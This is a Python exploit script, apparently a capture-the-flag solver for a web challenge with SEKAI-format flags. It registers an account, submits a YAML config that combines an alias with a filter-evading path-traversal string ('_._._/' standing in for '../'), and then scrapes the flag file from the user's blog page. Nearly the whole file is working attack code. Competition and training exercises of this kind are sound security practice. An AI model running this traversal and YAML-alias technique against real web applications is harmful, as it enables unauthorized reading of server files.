#!/usr/bin/env python3
import re
import secrets
import sys

import requests

url = sys.argv[1].rstrip("/")
session = requests.Session()
username = "u_" + secrets.token_hex(8)
password = secrets.token_hex(16)
response = session.post(url + "/register", data={"username": username, "password": password}, timeout=10)
response.raise_for_status()
assert session.cookies.get("session"), "registration failed"

traversal = "../../../flag".replace("../", "_._._/")
config = f"""user: &alias
  name: "{traversal}"
  password: {password}
  title: blog
blogs:
  - *alias
"""
response = session.post(url + "/config", data={"config": config}, allow_redirects=False, timeout=10)
assert response.status_code == 302, response.text
response = session.get(url + "/blog/" + username, timeout=10)
response.raise_for_status()
match = re.search(r"SEKAI\{[0-9a-f]{32}\}", response.text)
assert match, "YAML alias traversal did not return a fresh flag"
print(match.group(0))
